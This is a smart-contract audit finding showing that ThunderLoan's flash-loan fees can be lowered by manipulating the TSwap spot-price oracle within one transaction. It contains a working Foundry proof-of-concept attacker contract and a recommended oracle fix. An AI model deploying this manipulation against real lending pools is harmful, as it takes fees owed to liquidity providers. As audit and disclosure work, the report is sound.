# [M-01] Using a TSwap pool spot price as an oracle allows manipulating it within the same transaction to pay lower flash loan fees

**Target:** `src/protocol/OracleUpgradeable.sol` — `getPriceInWeth`; `src/protocol/ThunderLoan.sol` — `getCalculatedFee`
**Severity:** Medium (Impact: Medium · Likelihood: Medium)

## Summary

The flash loan fee is computed from the token's price in WETH, which
`OracleUpgradeable::getPriceInWeth` takes from the spot price of a TSwap pool (the
ratio between its reserves). That price can be moved with a swap within the same
transaction. A user can take a flash loan, perform a large swap that crashes the
token price, take a second flash loan whose fee is computed with the manipulated
price, repay everything and unwind the swap. LPs collect less fee than they should.

## Root cause

```solidity
// OracleUpgradeable.sol
    function getPriceInWeth(address token) public view returns (uint256) {
        address swapPoolOfToken = IPoolFactory(s_poolFactory).getPool(token);
@>      return ITSwapPool(swapPoolOfToken).getPriceOfOnePoolTokenInWeth();
    }

// ThunderLoan.sol
    function getCalculatedFee(IERC20 token, uint256 amount) public view returns (uint256 fee) {
@>      uint256 valueOfBorrowedToken = (amount * getPriceInWeth(address(token))) / s_feePrecision;
        fee = (valueOfBorrowedToken * s_flashLoanFee) / s_feePrecision;
    }
```

In an `x·y = k` AMM, the spot price is the ratio between reserves, and anyone can
move it with a swap. Reading it instantaneously, with no TWAP or external oracle,
makes it manipulable within a single transaction, especially when combined with
flash loans.

## Impact

Sequence (a single transaction):

1. Flash loan 1 of tokenA (fee computed at the normal price).
2. Swap tokenA → WETH on TSwap: the tokenA price drops.
3. Flash loan 2 of tokenA: its fee is computed with the manipulated price and is cheap.
4. Repay loan 2.
5. Swap WETH → tokenA to recover the tokens.
6. Repay loan 1.

With a 100 tokenA / 100 WETH pool and a 900 tokenA second loan, the fee drops from
2.70 to 1.20: LPs fail to collect 1.50 (55%) on that loan. The attacker bears the
loan 1 fee (0.15) and the swap losses (~0.20) as costs, for a net saving of ~1.15.

LPs lose yield (uncollected fees), not principal.

## Likelihood

Medium. It only pays off for someone who needs a large flash loan, and when the TSwap
pool has low liquidity relative to the loan: the saving must exceed the first loan's
fee and the cost of the swaps.

## Proof of Concept

The repo's TSwap mock (`MockTSwapPool`) always returns `1e18`, so it cannot
demonstrate the manipulation. The PoC includes a minimal `x·y = k` pool
(`MiniTSwapPool`, exposing the same price function as TSwap with a 0.3% swap fee), a
minimal factory and an attacker contract. It deploys ThunderLoan behind a proxy using
that factory, an LP deposits 1,000 tokenA, and the attacker executes the 6 steps. The
assertion checks that the fee for loan 2 is lower than the fee for an identical loan
without manipulation.

Note: loan 1 is repaid with a direct transfer to the `AssetToken`, because `repay`
reverts on nested flash loans of the same token (reported separately as Low).

Create `test/unit/M01OraclePoC.t.sol`:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Test, console } from "forge-std/Test.sol";
import { ERC20Mock } from "@openzeppelin/contracts/mocks/ERC20Mock.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { ThunderLoan } from "../../src/protocol/ThunderLoan.sol";

/// Minimal x*y=k pool (0.3% swap fee) exposing the same price function as TSwap
contract MiniTSwapPool {
    IERC20 public immutable i_poolToken;
    IERC20 public immutable i_weth;
    uint256 public s_reserveToken;
    uint256 public s_reserveWeth;

    constructor(IERC20 poolToken, IERC20 weth) {
        i_poolToken = poolToken;
        i_weth = weth;
    }

    function addLiquidity(uint256 tokenAmount, uint256 wethAmount) external {
        i_poolToken.transferFrom(msg.sender, address(this), tokenAmount);
        i_weth.transferFrom(msg.sender, address(this), wethAmount);
        s_reserveToken += tokenAmount;
        s_reserveWeth += wethAmount;
    }

    function swapTokenForWeth(uint256 tokenIn) external returns (uint256 wethOut) {
        uint256 tokenInWithFee = tokenIn * 997 / 1000;
        wethOut = s_reserveWeth * tokenInWithFee / (s_reserveToken + tokenInWithFee);
        i_poolToken.transferFrom(msg.sender, address(this), tokenIn);
        s_reserveToken += tokenIn;
        s_reserveWeth -= wethOut;
        i_weth.transfer(msg.sender, wethOut);
    }

    function swapWethForToken(uint256 wethIn) external returns (uint256 tokenOut) {
        uint256 wethInWithFee = wethIn * 997 / 1000;
        tokenOut = s_reserveToken * wethInWithFee / (s_reserveWeth + wethInWithFee);
        i_weth.transferFrom(msg.sender, address(this), wethIn);
        s_reserveWeth += wethIn;
        s_reserveToken -= tokenOut;
        i_poolToken.transfer(msg.sender, tokenOut);
    }

    function getPriceOfOnePoolTokenInWeth() external view returns (uint256) {
        return s_reserveWeth * 1e18 / s_reserveToken;
    }
}

contract MiniPoolFactory {
    mapping(address => address) public tokenToPool;

    function registerPool(address pool, address token) external {
        tokenToPool[token] = pool;
    }

    function getPool(address token) external view returns (address) {
        return tokenToPool[token];
    }
}

contract OracleAttacker {
    ThunderLoan thunderLoan;
    MiniTSwapPool pool;
    IERC20 tokenA;
    IERC20 weth;
    bool attacked;
    uint256 amountTwo;
    uint256 public feeOne;
    uint256 public feeTwo;

    constructor(ThunderLoan _thunderLoan, MiniTSwapPool _pool, IERC20 _tokenA, IERC20 _weth) {
        thunderLoan = _thunderLoan;
        pool = _pool;
        tokenA = _tokenA;
        weth = _weth;
    }

    function attack(uint256 amountOne, uint256 _amountTwo) external {
        amountTwo = _amountTwo;
        thunderLoan.flashloan(address(this), tokenA, amountOne, "");
    }

    function executeOperation(address, uint256 amount, uint256 fee, address, bytes calldata)
        external
        returns (bool)
    {
        address assetToken = address(thunderLoan.getAssetFromToken(tokenA));
        if (!attacked) {
            feeOne = fee;
            attacked = true;
            // 1. Dump tokenA into the pool -> tokenA price drops
            tokenA.approve(address(pool), amount);
            uint256 wethOut = pool.swapTokenForWeth(amount);
            // 2. Second flash loan priced with the manipulated oracle
            thunderLoan.flashloan(address(this), tokenA, amountTwo, "");
            // 3. Swap back and repay loan 1 (direct transfer: repay() reverts on nested loans)
            weth.approve(address(pool), wethOut);
            pool.swapWethForToken(wethOut);
            tokenA.transfer(assetToken, amount + fee);
        } else {
            feeTwo = fee;
            tokenA.transfer(assetToken, amount + fee);
        }
        return true;
    }
}

contract OracleManipulationTest is Test {
    ThunderLoan thunderLoan;
    MiniTSwapPool pool;
    MiniPoolFactory factory;
    ERC20Mock tokenA;
    ERC20Mock weth;
    address liquidityProvider = makeAddr("liquidityProvider");

    function setUp() public {
        tokenA = new ERC20Mock();
        weth = new ERC20Mock();

        // TSwap-like pool: 100 tokenA / 100 WETH (price 1)
        pool = new MiniTSwapPool(IERC20(address(tokenA)), IERC20(address(weth)));
        tokenA.mint(address(this), 100e18);
        weth.mint(address(this), 100e18);
        tokenA.approve(address(pool), 100e18);
        weth.approve(address(pool), 100e18);
        pool.addLiquidity(100e18, 100e18);

        factory = new MiniPoolFactory();
        factory.registerPool(address(pool), address(tokenA));

        ThunderLoan implementation = new ThunderLoan();
        ERC1967Proxy proxy = new ERC1967Proxy(address(implementation), "");
        thunderLoan = ThunderLoan(address(proxy));
        thunderLoan.initialize(address(factory));

        // LP deposits 1,000 tokenA
        thunderLoan.setAllowedToken(IERC20(address(tokenA)), true);
        tokenA.mint(liquidityProvider, 1000e18);
        vm.startPrank(liquidityProvider);
        tokenA.approve(address(thunderLoan), 1000e18);
        thunderLoan.deposit(IERC20(address(tokenA)), 1000e18);
        vm.stopPrank();
    }

    function test_oracleManipulationReducesFee() public {
        uint256 normalFee = thunderLoan.getCalculatedFee(IERC20(address(tokenA)), 900e18);

        OracleAttacker attacker =
            new OracleAttacker(thunderLoan, pool, IERC20(address(tokenA)), IERC20(address(weth)));
        tokenA.mint(address(attacker), 10e18); // covers fees + swap costs

        attacker.attack(50e18, 900e18);

        console.log("Normal fee for 900 tokenA:   ", normalFee);
        console.log("Fee paid on loan 1 (50):     ", attacker.feeOne());
        console.log("Fee paid on loan 2 (900):    ", attacker.feeTwo());

        assertLt(attacker.feeTwo(), normalFee);
    }
}
```

```bash
forge test --mt test_oracleManipulationReducesFee --match-path test/unit/M01OraclePoC.t.sol -vv
```

```
[PASS] test_oracleManipulationReducesFee()
  Normal fee for 900 tokenA:    2700000000000000000
  Fee paid on loan 1 (50):      150000000000000000
  Fee paid on loan 2 (900):     1201201201201201200
```

## Recommended Mitigation

Do not use an AMM spot price as an oracle. Use a decentralized oracle such as
Chainlink Price Feeds, with at most a TWAP as a fallback:

```diff
    function getPriceInWeth(address token) public view returns (uint256) {
-       address swapPoolOfToken = IPoolFactory(s_poolFactory).getPool(token);
-       return ITSwapPool(swapPoolOfToken).getPriceOfOnePoolTokenInWeth();
+       AggregatorV3Interface feed = s_priceFeeds[token];
+       (, int256 price,, uint256 updatedAt,) = feed.latestRoundData();
+       if (price <= 0 || block.timestamp - updatedAt > MAX_PRICE_AGE) revert ThunderLoan__StalePrice();
+       return uint256(price);
    }
```
